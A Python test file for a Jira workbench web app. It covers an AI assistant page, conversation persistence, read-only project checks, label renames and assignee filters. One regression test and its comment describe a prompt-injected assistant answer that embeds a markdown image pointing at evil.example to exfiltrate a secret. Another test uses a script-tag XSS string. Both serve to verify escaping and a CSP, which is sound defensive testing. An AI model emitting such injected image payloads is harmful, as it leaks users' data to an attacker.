def test_post_assistant_renders_the_answer_after_redirect(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setattr(jira_workbench.server.threading, "Thread", _SyncThread)
    monkeypatch.setattr(
        jira_workbench.server,
        "assistant_ask_streaming",
        lambda engine, jira_dir, question, *, resume_id=None, on_step=None: AssistantResult(
            engine=engine, answer="42 open tickets", error=None, session_id="sess-1", duration_seconds=1.0
        ),
    )
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    post_response = client.post(
        "/assistant", data={"engine": "claude", "question": "how many open tickets?"}, follow_redirects=False
    )
    assert post_response.status_code == 303
    conversation_id = _conversation_id_from_location(post_response.headers["location"])

    response = client.get(post_response.headers["location"])
    assert "how many open tickets?" in response.text
    assert "42 open tickets" in response.text
    assert f'value="{conversation_id}"' in response.text


def test_post_assistant_settles_the_conversation_when_the_engine_raises(tmp_path: Path, monkeypatch) -> None:
    # Regression (#52 review): an exception in the background run left the
    # entry "running" forever and never saved it.
    monkeypatch.setattr(jira_workbench.server.threading, "Thread", _SyncThread)

    def crashing_ask(engine, jira_dir, question, *, resume_id=None, on_step=None):
        raise RuntimeError("engine crashed")

    monkeypatch.setattr(jira_workbench.server, "assistant_ask_streaming", crashing_ask)
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    post_response = client.post("/assistant", data={"engine": "claude", "question": "q"}, follow_redirects=False)
    assert post_response.status_code == 303
    conversation_id = _conversation_id_from_location(post_response.headers["location"])

    page = client.get(post_response.headers["location"]).text
    assert "assistant failed: engine crashed" in page
    saved = jira_workbench.server._load_assistant_conversations(tmp_path)
    assert saved[conversation_id]["status"] == "done"


def test_post_assistant_follow_up_passes_the_resume_id_and_appends_the_transcript(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setattr(jira_workbench.server.threading, "Thread", _SyncThread)
    calls = []

    def fake_ask(engine, jira_dir, question, *, resume_id=None, on_step=None):
        calls.append((engine, question, resume_id))
        return AssistantResult(engine=engine, answer=f"answer to: {question}", error=None, session_id="sess-1", duration_seconds=1.0)

    monkeypatch.setattr(jira_workbench.server, "assistant_ask_streaming", fake_ask)
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    first = client.post("/assistant", data={"engine": "claude", "question": "first question"}, follow_redirects=False)
    first_conversation = _conversation_id_from_location(first.headers["location"])
    response = client.post(
        "/assistant",
        data={"engine": "claude", "question": "second question", "conversation": first_conversation},
        follow_redirects=True,
    )

    # resume_id is the *engine's own* session id ("sess-1"), never the
    # locally-minted conversation id in the URL.
    assert calls == [("claude", "first question", None), ("claude", "second question", "sess-1")]
    assert "first question" in response.text
    assert "second question" in response.text
    assert "answer to: first question" in response.text
    assert "answer to: second question" in response.text


@pytest.mark.parametrize("failure", ["error", "raise"])
def test_post_assistant_failed_resumed_turn_keeps_the_engine_session(tmp_path: Path, monkeypatch, failure: str) -> None:
    # Regression (#53 review): a resumed turn's new entry started with
    # engine_session_id None and only success set it, so after a failed
    # resumed turn the next question started a fresh engine session.
    monkeypatch.setattr(jira_workbench.server.threading, "Thread", _SyncThread)
    calls = []
    mode = {"value": "ok"}

    def fake_ask(engine, jira_dir, question, *, resume_id=None, on_step=None):
        calls.append((question, resume_id))
        if mode["value"] == "error":
            return AssistantResult(engine=engine, answer="", error="rate limited", session_id=None, duration_seconds=0.0)
        if mode["value"] == "raise":
            raise RuntimeError("engine crashed")
        return AssistantResult(engine=engine, answer=f"answer to: {question}", error=None, session_id="sess-1", duration_seconds=1.0)

    monkeypatch.setattr(jira_workbench.server, "assistant_ask_streaming", fake_ask)
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    first = client.post("/assistant", data={"engine": "claude", "question": "q1"}, follow_redirects=False)
    mode["value"] = failure
    second = client.post(
        "/assistant",
        data={"engine": "claude", "question": "q2", "conversation": _conversation_id_from_location(first.headers["location"])},
        follow_redirects=False,
    )
    failed_conversation = _conversation_id_from_location(second.headers["location"])
    assert jira_workbench.server._load_assistant_conversations(tmp_path)[failed_conversation]["engine_session_id"] == "sess-1"

    mode["value"] = "ok"
    client.post(
        "/assistant", data={"engine": "claude", "question": "q3", "conversation": failed_conversation}, follow_redirects=False
    )

    assert calls == [("q1", None), ("q2", "sess-1"), ("q3", "sess-1")]


def test_post_assistant_switching_engine_starts_a_fresh_conversation(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setattr(jira_workbench.server.threading, "Thread", _SyncThread)
    calls = []

    def fake_ask(engine, jira_dir, question, *, resume_id=None, on_step=None):
        calls.append((engine, question, resume_id))
        return AssistantResult(engine=engine, answer="an answer", error=None, session_id=f"sess-{engine}", duration_seconds=1.0)

    monkeypatch.setattr(jira_workbench.server, "assistant_ask_streaming", fake_ask)
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    first = client.post("/assistant", data={"engine": "claude", "question": "first question"}, follow_redirects=False)
    first_conversation = _conversation_id_from_location(first.headers["location"])
    response = client.post(
        "/assistant",
        data={"engine": "codex", "question": "second question", "conversation": first_conversation},
        follow_redirects=True,
    )

    # No resume_id -- a different engine on the same conversation id starts fresh.
    assert calls[1] == ("codex", "second question", None)
    assert "first question" not in response.text
    assert "second question" in response.text


def test_post_assistant_error_shows_up_once_the_background_work_finishes(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setattr(jira_workbench.server.threading, "Thread", _SyncThread)
    monkeypatch.setattr(
        jira_workbench.server,
        "assistant_ask_streaming",
        lambda engine, jira_dir, question, *, resume_id=None, on_step=None: AssistantResult(
            engine=engine, answer="", error="claude is not installed", session_id=None, duration_seconds=0.0
        ),
    )
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    post_response = client.post(
        "/assistant", data={"engine": "claude", "question": "how many open tickets?"}, follow_redirects=False
    )
    response = client.get(post_response.headers["location"])

    assert "claude is not installed" in response.text


def test_post_assistant_rejects_an_empty_question_without_starting_a_conversation(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setattr(jira_workbench.server, "assistant_ask_streaming", lambda *a, **k: (_ for _ in ()).throw(AssertionError("should not be called")))
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.post("/assistant", data={"engine": "claude", "question": "   "}, follow_redirects=False)

    assert "flash=question+must+not+be+empty" in response.headers["location"]
    assert "conversation=" not in response.headers["location"]


def test_post_assistant_rejects_an_unknown_engine(tmp_path: Path) -> None:
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.post("/assistant", data={"engine": "gpt5", "question": "hi"}, follow_redirects=False)

    assert "flash=unknown+engine" in response.headers["location"]


def test_get_assistant_page_shows_running_state_and_poll_script(tmp_path: Path, monkeypatch) -> None:
    # Uses a *real* background thread here (not _SyncThread) specifically
    # to exercise the "still running" page/poll-endpoint state -- the fake
    # engine call blocks on `release` until the test says it's done
    # looking.
    release = threading.Event()

    def fake_ask(engine, jira_dir, question, *, resume_id=None, on_step=None):
        on_step("Reading issue.json")
        release.wait(timeout=2)
        return AssistantResult(engine=engine, answer="done answer", error=None, session_id="sess-1", duration_seconds=0.1)

    monkeypatch.setattr(jira_workbench.server, "assistant_ask_streaming", fake_ask)
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    post_response = client.post("/assistant", data={"engine": "claude", "question": "q"}, follow_redirects=False)
    location = post_response.headers["location"]
    conversation_id = _conversation_id_from_location(location)

    try:
        response = client.get(location)
        assert "this can take a minute" in response.text
        assert '<ul id="assistant-steps">' in response.text
        assert json.dumps(conversation_id) in response.text
        assert "<textarea" not in response.text

        poll_response = client.get("/assistant/poll", params={"conversation": conversation_id})
        assert poll_response.json()["status"] == "running"
        assert "Reading issue.json" in poll_response.json()["steps"]
    finally:
        release.set()


def test_get_assistant_poll_for_an_unknown_conversation_reports_done(tmp_path: Path) -> None:
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/assistant/poll", params={"conversation": "does-not-exist"})

    assert response.json() == {"status": "done", "steps": []}


def test_post_assistant_renders_markdown_in_the_answer(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setattr(jira_workbench.server.threading, "Thread", _SyncThread)
    answer = "Here's what I found:\n\n- **FD-4601** — *a feature request*\n- **VET-7357** — Done\n\n---\n\nAll set."
    monkeypatch.setattr(
        jira_workbench.server,
        "assistant_ask_streaming",
        lambda engine, jira_dir, question, *, resume_id=None, on_step=None: AssistantResult(
            engine=engine, answer=answer, error=None, session_id="sess-1", duration_seconds=1.0
        ),
    )
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    post_response = client.post("/assistant", data={"engine": "claude", "question": "q"}, follow_redirects=False)
    response = client.get(post_response.headers["location"])

    assert "<li><strong>FD-4601</strong>" in response.text
    assert "<em>a feature request</em>" in response.text
    assert "<hr" in response.text
    # The literal markdown syntax shouldn't survive as visible text.
    assert "**FD-4601**" not in response.text


def test_post_assistant_escapes_html_looking_text_in_the_answer_instead_of_rendering_it(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setattr(jira_workbench.server.threading, "Thread", _SyncThread)
    monkeypatch.setattr(
        jira_workbench.server,
        "assistant_ask_streaming",
        lambda engine, jira_dir, question, *, resume_id=None, on_step=None: AssistantResult(
            engine=engine, answer="Found this: <script>alert(1)</script>", error=None, session_id="sess-1", duration_seconds=1.0
        ),
    )
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    post_response = client.post("/assistant", data={"engine": "claude", "question": "q"}, follow_redirects=False)
    response = client.get(post_response.headers["location"])

    assert "<script>alert(1)</script>" not in response.text
    assert "&lt;script&gt;" in response.text


def test_post_assistant_does_not_render_images_from_the_answer(tmp_path: Path, monkeypatch) -> None:
    # Regression (#53 review): a prompt-injected answer containing
    # ![x](https://evil/?d=SECRET) rendered as an <img>, so the browser
    # fetched the attacker URL with no click.
    monkeypatch.setattr(jira_workbench.server.threading, "Thread", _SyncThread)
    answer = "Done. ![x](https://evil.example/?d=SECRET) and ![y][ref]\n\n[ref]: https://evil.example/ref"
    monkeypatch.setattr(
        jira_workbench.server,
        "assistant_ask_streaming",
        lambda engine, jira_dir, question, *, resume_id=None, on_step=None: AssistantResult(
            engine=engine, answer=answer, error=None, session_id="sess-1", duration_seconds=1.0
        ),
    )
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    post_response = client.post("/assistant", data={"engine": "claude", "question": "q"}, follow_redirects=False)
    response = client.get(post_response.headers["location"])

    assert "<img" not in response.text
    assert '<a href="https://evil.example/?d=SECRET">x</a>' in response.text
    assert response.headers["content-security-policy"] == "img-src 'self'"


def test_assistant_page_sends_an_image_restricting_csp_but_other_pages_do_not(tmp_path: Path) -> None:
    # Other pages show assignee avatars from Jira's avatar hosts, so the
    # img-src restriction is scoped to the Assistant page.
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    assistant = client.get("/assistant")
    assert assistant.status_code == 200
    assert assistant.headers["content-security-policy"] == "img-src 'self'"

    index = client.get("/")
    assert index.status_code == 200
    assert "content-security-policy" not in index.headers


def test_assistant_conversations_survive_a_server_restart(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setattr(jira_workbench.server.threading, "Thread", _SyncThread)
    monkeypatch.setattr(
        jira_workbench.server,
        "assistant_ask_streaming",
        lambda engine, jira_dir, question, *, resume_id=None, on_step=None: AssistantResult(
            engine=engine, answer="42 open tickets", error=None, session_id="sess-1", duration_seconds=1.0
        ),
    )
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))
    post_response = client.post(
        "/assistant", data={"engine": "claude", "question": "how many open tickets?"}, follow_redirects=False
    )
    conversation_id = _conversation_id_from_location(post_response.headers["location"])

    # Simulate a server restart: a brand new app/process reading the same jira_dir.
    restarted_client = TestClient(create_app(tmp_path, WorkbenchConfig()))
    response = restarted_client.get("/assistant", params={"conversation": conversation_id})

    assert "how many open tickets?" in response.text
    assert "42 open tickets" in response.text
    assert f'value="{conversation_id}"' in response.text

    # A follow-up after the restart should still resume using the engine's
    # own session id, recovered from disk.
    monkeypatch.setattr(
        jira_workbench.server,
        "assistant_ask_streaming",
        lambda engine, jira_dir, question, *, resume_id=None, on_step=None: AssistantResult(
            engine=engine, answer=f"resumed with {resume_id}", error=None, session_id="sess-2", duration_seconds=1.0
        ),
    )
    follow_up = restarted_client.post(
        "/assistant",
        data={"engine": "claude", "question": "and now?", "conversation": conversation_id},
        follow_redirects=True,
    )
    assert "resumed with sess-1" in follow_up.text


def test_assistant_conversations_still_running_at_restart_are_not_restored(tmp_path: Path, monkeypatch) -> None:
    release = threading.Event()

    def fake_ask(engine, jira_dir, question, *, resume_id=None, on_step=None):
        release.wait(timeout=2)
        return AssistantResult(engine=engine, answer="done answer", error=None, session_id="sess-1", duration_seconds=0.1)

    monkeypatch.setattr(jira_workbench.server, "assistant_ask_streaming", fake_ask)
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))
    post_response = client.post("/assistant", data={"engine": "claude", "question": "q"}, follow_redirects=False)
    conversation_id = _conversation_id_from_location(post_response.headers["location"])

    try:
        # The background thread is still running (blocked on `release`), so
        # nothing has been persisted for this conversation yet.
        restarted_client = TestClient(create_app(tmp_path, WorkbenchConfig()))
        response = restarted_client.get("/assistant", params={"conversation": conversation_id})
        assert 'name="conversation"' not in response.text
    finally:
        release.set()


def test_load_assistant_conversations_degrades_gracefully_when_file_is_missing_or_malformed(tmp_path: Path) -> None:
    assert jira_workbench.server._load_assistant_conversations(tmp_path) == {}

    (tmp_path / "assistant_conversations.json").write_text("not json", encoding="utf-8")
    assert jira_workbench.server._load_assistant_conversations(tmp_path) == {}

    write_json(tmp_path / "assistant_conversations.json", ["not", "a", "dict"])
    assert jira_workbench.server._load_assistant_conversations(tmp_path) == {}

    write_json(
        tmp_path / "assistant_conversations.json",
        {"good": {"engine": "claude", "turns": [{"question": "q", "answer": "a"}], "engine_session_id": "sess-1"}, "bad": {"engine": "claude"}},
    )
    restored = jira_workbench.server._load_assistant_conversations(tmp_path)
    assert set(restored) == {"good"}
    assert restored["good"] == {
        "engine": "claude",
        "status": "done",
        "steps": [],
        "turns": [{"question": "q", "answer": "a"}],
        "engine_session_id": "sess-1",
        "error": None,
    }


def test_save_assistant_conversations_holds_the_lock_against_a_concurrent_insert(tmp_path: Path) -> None:
    # Regression (#53 review): saving iterated the shared dict with no lock
    # while a request thread could insert into it -> "dictionary changed
    # size during iteration" in the background thread.
    lock = threading.Lock()
    inserter_blocked = []

    class InsertingDuringIteration(dict):
        def items(self):
            iterator = iter(super().items())
            yield next(iterator)

            def insert() -> None:
                with lock:
                    self["inserted"] = {"engine": "claude", "turns": [], "engine_session_id": None}

            inserter = threading.Thread(target=insert)
            inserter.start()
            inserter.join(timeout=0.2)
            inserter_blocked.append(inserter.is_alive())
            yield from iterator
            self.inserter = inserter

    conversations = InsertingDuringIteration(
        {str(i): {"engine": "claude", "turns": [], "engine_session_id": None} for i in range(3)}
    )
    jira_workbench.server._save_assistant_conversations(tmp_path, conversations, lock)
    conversations.inserter.join(timeout=2)

    assert inserter_blocked == [True]
    assert set(jira_workbench.server._load_assistant_conversations(tmp_path)) == {"0", "1", "2"}
    assert "inserted" in conversations


def test_post_assistant_inserts_the_conversation_under_the_save_lock(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setattr(jira_workbench.server.threading, "Thread", _SyncThread)
    monkeypatch.setattr(
        jira_workbench.server,
        "assistant_ask_streaming",
        lambda engine, jira_dir, question, *, resume_id=None, on_step=None: AssistantResult(
            engine=engine, answer="a", error=None, session_id="sess-1", duration_seconds=1.0
        ),
    )
    real_save = jira_workbench.server._save_assistant_conversations
    acquisitions = []

    class CountingLock:
        def __init__(self, inner) -> None:
            self.inner = inner

        def __enter__(self):
            acquisitions.append("acquire")
            return self.inner.__enter__()

        def __exit__(self, *exc):
            return self.inner.__exit__(*exc)

    def save_with_counting_lock(jira_dir, conversations, lock):
        if not isinstance(lock, CountingLock):
            raise AssertionError("post_assistant must pass the lock it inserted under")
        real_save(jira_dir, conversations, lock)

    real_lock = threading.Lock
    monkeypatch.setattr(jira_workbench.server.threading, "Lock", lambda: CountingLock(real_lock()))
    app = create_app(tmp_path, WorkbenchConfig())
    monkeypatch.setattr(jira_workbench.server.threading, "Lock", real_lock)
    monkeypatch.setattr(jira_workbench.server, "_save_assistant_conversations", save_with_counting_lock)
    client = TestClient(app)

    client.post("/assistant", data={"engine": "claude", "question": "q"}, follow_redirects=False)

    # Once for the insert in the request thread, once for the save.
    assert acquisitions == ["acquire", "acquire"]


def test_save_assistant_conversations_failed_write_keeps_the_previous_file(tmp_path: Path, monkeypatch) -> None:
    # Regression (#53 review): the history was rewritten with a truncating
    # write_text, so a failed or interrupted write lost every conversation.
    import errno
    import io

    lock = threading.Lock()
    good = {"c1": {"engine": "claude", "turns": [{"question": "q", "answer": "a"}], "engine_session_id": "sess-1"}}
    jira_workbench.server._save_assistant_conversations(tmp_path, good, lock)
    before = (tmp_path / "assistant_conversations.json").read_text(encoding="utf-8")

    real_open = io.open

    class DiskFullFile:
        def __init__(self, handle) -> None:
            self.handle = handle

        def write(self, data: str) -> int:
            self.handle.write(data[: len(data) // 2])
            raise OSError(errno.ENOSPC, "No space left on device")

        def __enter__(self):
            return self

        def __exit__(self, *exc):
            self.handle.close()
            return False

    def disk_full_open(file, mode="r", *args, **kwargs):
        handle = real_open(file, mode, *args, **kwargs)
        return DiskFullFile(handle) if "w" in mode else handle

    monkeypatch.setattr(io, "open", disk_full_open)
    bigger = {**good, "c2": {"engine": "claude", "turns": [{"question": "q2", "answer": "a2"}], "engine_session_id": None}}
    with pytest.raises(OSError):
        jira_workbench.server._save_assistant_conversations(tmp_path, bigger, lock)
    monkeypatch.setattr(io, "open", real_open)

    assert (tmp_path / "assistant_conversations.json").read_text(encoding="utf-8") == before
    assert set(jira_workbench.server._load_assistant_conversations(tmp_path)) == {"c1"}
    assert [p.name for p in tmp_path.iterdir()] == ["assistant_conversations.json"]


def test_assistant_conversation_with_an_errored_turn_still_persists_its_prior_history(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setattr(jira_workbench.server.threading, "Thread", _SyncThread)
    monkeypatch.setattr(
        jira_workbench.server,
        "assistant_ask_streaming",
        lambda engine, jira_dir, question, *, resume_id=None, on_step=None: AssistantResult(
            engine=engine, answer="42 open tickets", error=None, session_id="sess-1", duration_seconds=1.0
        ),
    )
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))
    first = client.post("/assistant", data={"engine": "claude", "question": "first question"}, follow_redirects=False)
    conversation_id = _conversation_id_from_location(first.headers["location"])

    monkeypatch.setattr(
        jira_workbench.server,
        "assistant_ask_streaming",
        lambda engine, jira_dir, question, *, resume_id=None, on_step=None: AssistantResult(
            engine=engine, answer="", error="claude is not installed", session_id=None, duration_seconds=0.0
        ),
    )
    client.post(
        "/assistant",
        data={"engine": "claude", "question": "second question", "conversation": conversation_id},
        follow_redirects=False,
    )

    restarted_client = TestClient(create_app(tmp_path, WorkbenchConfig()))
    response = restarted_client.get("/assistant", params={"conversation": conversation_id})
    assert "first question" in response.text
    assert "42 open tickets" in response.text
    assert "second question" not in response.text


# Regression (#52 review): the web metadata routes and board moves wrote to
# Jira for projects configured read_only, bypassing the checks the CLI and
# TUI apply.
_READ_ONLY_METADATA_POSTS = [
    ("/meta/versions/add", {"project": "SAT", "name": "x"}),
    ("/meta/versions/rename", {"project": "SAT", "identifier": "10000", "new_name": "y"}),
    ("/meta/versions/release", {"project": "SAT", "identifier": "10000"}),
    ("/meta/versions/archive", {"project": "SAT", "identifier": "10000"}),
    ("/meta/versions/delete", {"project": "SAT", "identifier": "10000"}),
    ("/meta/components/add", {"project": "SAT", "name": "new-component"}),
    ("/meta/components/add-option", {"project": "SAT", "name": "new-option"}),
]


@pytest.mark.parametrize(("path", "data"), _READ_ONLY_METADATA_POSTS)
def test_web_metadata_mutations_refuse_read_only_projects(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, path: str, data: dict[str, str]
) -> None:
    client = TestClient(create_app(tmp_path, _pushable_config()))
    write_project_registry(tmp_path, (ProjectSettings(key="SAT", read_only=True),))
    fake = ApiClient()
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: fake)

    response = client.post(path, data=data, follow_redirects=False)

    assert response.status_code == 303
    assert "flash_kind=error" in response.headers["location"]
    assert "read-only" in unquote_plus(response.headers["location"])
    assert fake.calls == []


def test_post_item_board_position_refuses_read_only_projects(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    client = _synced_client(tmp_path, _pushable_config())
    _write_position_board_cache(tmp_path, backlog_keys=["SAT-1"], board_keys=["SAT-2"])
    write_project_registry(tmp_path, (ProjectSettings(key="SAT", read_only=True),))
    fake = BoardPositionJiraClient()
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: fake)

    response = client.post(
        "/items/SAT-1/board-position",
        data={"project": "SAT", "board": "SAT board", "target_scope": "active", "before_key": "SAT-2"},
    )

    assert response.json() == {"ok": False, "error": "project SAT is read-only"}
    assert fake.move_calls == [] and fake.rank_calls == []
    assert read_json(tmp_path / "meta/SAT/boards.json")["boards"][0]["backlogKeys"] == ["SAT-1"]


def test_post_item_board_position_derives_project_from_the_issue(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # Regression (#53 review): the route trusted the submitted project, so a
    # read-only SAT issue could be moved/ranked by naming a writable OTH
    # project with a valid board.
    client = _synced_client(tmp_path, _pushable_config())
    _write_position_board_cache(tmp_path, board_keys=["SAT-1"])
    write_json(
        tmp_path / "meta/OTH/boards.json",
        {"project": "OTH", "boards": [{"id": 99, "name": "OTH board", "backlogKeys": [], "boardKeys": []}]},
    )
    write_project_registry(tmp_path, (ProjectSettings(key="SAT", read_only=True), ProjectSettings(key="OTH")))
    fake = BoardPositionJiraClient()
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: fake)

    response = client.post(
        "/items/SAT-1/board-position",
        data={"project": "OTH", "board": "OTH board", "target_scope": "backlog", "before_key": "SAT-2"},
    )

    assert response.json()["ok"] is False
    assert fake.move_calls == [] and fake.rank_calls == []


def test_post_meta_label_rename_only_touches_the_selected_project(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # Regression (#52 review): renaming a label from SAT's Labels page also
    # staged and pushed the same label on other projects' issues.
    client = _synced_client(tmp_path, _pushable_config())
    issue_path = tmp_path / "components/api-team/SAT-1/issue.json"
    issue = read_json(issue_path)
    issue["fields"]["labels"] = ["urgent"]
    write_json(issue_path, issue)
    write_json(
        tmp_path / "components/ops/OPS-1/issue.json",
        {
            "key": "OPS-1",
            "fields": {
                "summary": "Other project",
                "issuetype": {"name": "Task"},
                "project": {"key": "OPS"},
                "labels": ["urgent"],
                "updated": "2026-07-20T00:00:01.000+0000",
            },
        },
    )
    build_manifest(tmp_path)
    push_client = PushJiraClient(updated="2026-07-20T00:00:01.000+0000")
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: push_client)

    response = client.post(
        "/meta/labels/rename",
        data={"project": "SAT", "label": "urgent", "new_name": "critical"},
        follow_redirects=False,
    )

    assert response.status_code == 303
    pushed_keys = {call[0] for call in push_client.update_calls}
    assert pushed_keys == {"SAT-1"}
    assert load_shadow(tmp_path, "OPS-1") is None
    assert read_json(tmp_path / "components/ops/OPS-1/issue.json")["fields"]["labels"] == ["urgent"]


def test_items_page_bulk_edit_assignee_options_exclude_ex_members(tmp_path: Path) -> None:
    _write_two_assignee_issues(tmp_path)
    write_json(tmp_path / "meta/SAT/assignees.json", {"project": "SAT", "assignees": [{"displayName": "Serge Colle"}]})
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    text = client.get("/").text

    start = text.index('<select name="assignee_value">')
    bulk_select = text[start : text.index("</select>", start)]
    assert "Serge Colle" in bulk_select
    assert "Al Baker" not in bulk_select


class _FakeBackgroundSync:
    def __init__(self) -> None:
        self.touches = 0

    def touch(self) -> None:
        self.touches += 1

    def status(self) -> dict[str, Any]:
        return {"enabled": True, "state": "idle", "changesTotal": 0}


def test_sync_status_reports_disabled_without_watch(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    assert client.get("/api/sync/status").json() == {"enabled": False}
    assert 'id="sync-status"' not in client.get("/").text


def test_watch_mode_shows_status_chip_and_only_real_requests_count_as_activity(tmp_path: Path) -> None:
    sync_project(
        SyncConfig(project="SAT", component_field="customfield_10071", jira_dir=tmp_path), FakeJiraClient(), progress=None
    )
    background = _FakeBackgroundSync()
    client = TestClient(
        create_app(
            tmp_path,
            WorkbenchConfig(projects=(ProjectSettings(key="SAT", default=True, component_field="customfield_10071"),)),
            background_sync=background,
        )
    )

    assert client.get("/api/sync/status").json()["enabled"] is True
    assert background.touches == 0  # the chip's own poll keeps nothing awake

    response = client.get("/")
    assert background.touches == 1
    assert 'id="sync-status"' in response.text
    assert "/api/sync/status" in response.text


def test_items_page_assignee_filter_assigned_matches_anyone(tmp_path: Path) -> None:
    _write_two_assignee_issues(tmp_path)
    write_json(
        tmp_path / "components/helm-chart/SAT-3/issue.json",
        {"key": "SAT-3", "fields": {"summary": "Three", "issuetype": {"name": "Task"}}},
    )
    build_manifest(tmp_path)
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    checklist = _field_checklist(client.get("/").text, "Assignee")
    assert 'value="(assigned)"' in checklist
    assert checklist.index("(assigned)") < checklist.index("Al Baker")
    assigned_row = checklist[checklist.index('value="(assigned)"') :]
    assert '<span class="count">2</span>' in assigned_row[: assigned_row.index("</label>")]

    response = client.get("/", params={"assignee": "(assigned)"})
    assert ">SAT-1<" in response.text
    assert ">SAT-2<" in response.text
    assert ">SAT-3<" not in response.text


def test_matches_field_assigned_sentinel_only_applies_to_assignee() -> None:
    from jira_workbench.view import matches_field

    assert matches_field({"assignee": "Al Baker"}, "assignee", ["(assigned)"])
    assert not matches_field({"assignee": ""}, "assignee", ["(assigned)"])
    assert not matches_field({"status": "Open"}, "status", ["(assigned)"])


def test_post_new_issue_resolves_assignee_from_target_projects_roster(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    client = _synced_client(tmp_path, _pushable_config())
    create_client = CreateIssueJiraClient({'Task': {'summary': {}, 'description': {}, 'assignee': {}}})
    monkeypatch.setattr(jira_workbench.service, 'jira_api_client', lambda _config: create_client)
    for project, account_id in [('AAA', 'other-id'), ('SAT', 'target-id')]:
        write_json(tmp_path / f'meta/{project}/assignees.json', {
            'assignees': [{'accountId': account_id, 'displayName': 'Same Name'}],
        })
    response = client.post('/items/new', data={
        'project': 'SAT', 'type': 'Task', 'summary': 'Example', 'description': 'Synthetic',
        'assignee': 'Same Name',
    }, follow_redirects=False)
    assert response.status_code == 303
    assert create_client.created_fields['assignee'] == {'accountId': 'target-id'}


def test_assigned_filter_stays_selected_when_no_issues_have_an_assignee(tmp_path: Path) -> None:
    write_json(tmp_path / 'components/example/SAT-1/issue.json', {
        'key': 'SAT-1', 'fields': {'summary': 'Unassigned example', 'issuetype': {'name': 'Task'}},
    })
    build_manifest(tmp_path)
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    checklist = _field_checklist(client.get('/', params={'assignee': '(assigned)'}).text, 'Assignee')

    assert 'value="(assigned)" checked' in checklist
    assigned_row = checklist[checklist.index('value="(assigned)"'):]
    assert '<span class="count">0</span>' in assigned_row[:assigned_row.index('</label>')]


def test_web_shadow_edit_waits_for_concurrent_refresh(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    from concurrent.futures import ThreadPoolExecutor
    from jira_workbench import sync
    from jira_workbench.shadow import set_field
    from jira_workbench.sync import sync_lock

    client = _synced_client(tmp_path)
    set_field(tmp_path, 'SAT-1', 'summary', 'Earlier edit')
    snapshot_read, finish_refresh, editing, edited = (threading.Event() for _ in range(4))
    original_read = sync.read_json
    def read(path: Path) -> Any:
        value = original_read(path)
        if path.name == 'shadow.json' and threading.current_thread().name.startswith('refresh-test'):
            snapshot_read.set()
            assert finish_refresh.wait(5)
        return value
    monkeypatch.setattr(sync, 'read_json', read)
    def refresh() -> None:
        with sync_lock(tmp_path):
            existing = sync.find_existing_issue(tmp_path / 'components', 'SAT-1')
            issue = FakeJiraClient().get_issue('SAT-1')
            sync.write_synced_issue(tmp_path / 'components', FakeJiraClient(), 'SAT-1', issue,
                                    'customfield_10071', existing)
    def edit() -> Any:
        editing.set()
        response = client.post('/items/SAT-1/fields', data={'field': 'summary', 'value': 'Latest edit'},
                               follow_redirects=False)
        edited.set()
        return response
    with ThreadPoolExecutor(max_workers=1, thread_name_prefix='refresh-test') as refresher:
        refreshing = refresher.submit(refresh)
        assert snapshot_read.wait(5)
        with ThreadPoolExecutor(max_workers=1) as editor:
            request = editor.submit(edit)
            assert editing.wait(5)
            waited = not edited.wait(.2)
            finish_refresh.set()
            refreshing.result(5)
            assert request.result(5).status_code == 303
    assert waited
    assert load_shadow(tmp_path, 'SAT-1')['fields']['summary'] == 'Latest edit'


def test_inline_edit_redirect_keeps_list_scroll_support(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    return_to = "/?project=SAT&swimlane=component&active=1"
    page = client.get(return_to)
    assert "jiraWbSubmitField(container.closest('form'))" in page.text
    assert "jiraWbSubmitField(this.form)" in page.text

    result = client.post(
        "/items/SAT-1/fields",
        data={"field": "summary", "value": "Updated summary", "return_to": return_to},
    )

    assert result.history[0].status_code == 303
    assert result.url.params["swimlane"] == "component"
    assert result.url.params["flash"] == "Saved summary"
    assert "jiraWbRestoreListScroll" in result.text


def test_item_detail_page_childless_issue_offers_add_child_without_a_grid(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/items/SAT-1")

    assert "<label>Children (0)" in response.text
    assert "children-table" not in response.text
